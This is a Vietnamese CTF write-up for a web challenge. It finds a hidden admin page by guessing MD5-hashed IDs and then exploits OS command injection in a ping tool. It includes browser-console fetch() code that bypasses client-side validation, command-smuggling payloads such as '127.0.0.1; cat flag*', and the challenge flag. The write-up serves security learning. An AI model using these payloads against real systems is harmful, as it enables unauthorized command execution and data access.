# Writeup: Monitor Breaker (Web/CTF)

## 1. Phân tích ban đầu (Reconnaissance)
Thử thách cung cấp một giao diện quản trị hệ thống với 3 tính năng:
*   **Performance Monitor:** Đường dẫn `/_sys/c4ca4238a0b923820dcc509a6f75849b`
*   **System Logs:** Đường dẫn `/_sys/c81e728d9d4c2f636f067f89cc14862c`
*   **Network Health:** Bị vô hiệu hóa trên giao diện.

Quan sát các đường dẫn, ta nhận thấy các chuỗi ký tự lạ thực chất là mã hóa MD5 của các số tự nhiên:
*   `c4ca4238...` = `md5("1")`
*   `c81e728d...` = `md5("2")`

**Kỹ thuật:** IDOR (Insecure Direct Object Reference) / Hidden Endpoint Discovery.

## 2. Tìm kiếm trang ẩn (Endpoint Discovery)
Dự đoán có một trang quản trị khác nằm ở ID `0`. Thực hiện mã hóa MD5 cho số `0`, ta được chuỗi: `cfcd208495d565ef66e7dff9f98764da`.

Truy cập URL: `/_sys/cfcd208495d565ef66e7dff9f98764da`, ta tìm thấy trang **Network Ping Tool**. Trang này cho phép nhập địa chỉ IP để kiểm tra kết nối.

## 3. Xác định lỗ hổng (Vulnerability Identification)
Tính năng Ping thường được thực thi bằng cách nối chuỗi đầu vào vào một lệnh shell trên server (ví dụ: `ping -c 4 [input]`). Đây là kịch bản điển hình của lỗ hổng **OS Command Injection**.

Tuy nhiên, trang web áp dụng hai lớp bảo vệ ở phía Client (Trình duyệt):
1.  **HTML Pattern:** Chỉ cho phép nhập số và một vài ký tự điều khiển.
2.  **JavaScript Validation:** Một đoạn code `replace(/[a-zA-Z]/g, '')` sẽ tự động xóa mọi chữ cái khi bạn gõ vào ô input.

## 4. Khai thác (Exploitation)

### Bước 1: Bypass Client-side Validation
Vì các lớp bảo vệ chỉ nằm ở trình duyệt (JavaScript/HTML), ta có thể vượt qua chúng bằng cách sử dụng **Developer Console (F12)** để gửi yêu cầu HTTP POST trực tiếp đến server thông qua hàm `fetch()`.

### Bước 2: Liệt kê tệp tin (Listing files)
Sử dụng toán tử `;` trong shell để kết thúc lệnh `ping` và thực thi lệnh `ls -la`.
**Payload:** `target=127.0.0.1; ls -la`

Thực thi lệnh trong Console:
```javascript
var formData = new FormData();
formData.append('target', '127.0.0.1; ls -la');
formData.append('command_type', 'ping');

fetch('/_sys/cfcd208495d565ef66e7dff9f98764da', {
    method: 'POST',
    body: formData
}).then(res => res.json()).then(data => console.log(data.output));
```
Kết quả trả về danh sách file, trong đó có một file tên là: `flag-9d444ad0f475b52e79a1713f25646dce.txt`.

### Bước 3: Đọc Flag
Sử dụng lệnh `cat` để đọc nội dung file flag. Để nhanh gọn, ta có thể dùng ký tự đại diện `*`.
**Payload:** `target=127.0.0.1; cat flag*`

```javascript
// ... tương tự như trên, thay đổi target thành:
formData.append('target', '127.0.0.1; cat flag*');
```

**Kết quả:** Server trả về flag nằm trong nội dung file.

## 5. Kết luận
*   **Flag:** `RS{1_br0k3_17_e6ebced80740d006889f26ceeeee666b}`
*   **Bài học:** 
    1. Không bao giờ tin tưởng vào các biện pháp bảo mật chỉ thực hiện ở phía Client (JavaScript/HTML validation).
    2. Các endpoint nhạy cảm cần được bảo vệ bằng cơ chế xác thực thay vì chỉ dùng mã hóa ID (như MD5).
    3. Phải lọc (sanitize) dữ liệu đầu vào nghiêm ngặt trước khi đưa vào các hàm thực thi lệnh hệ thống.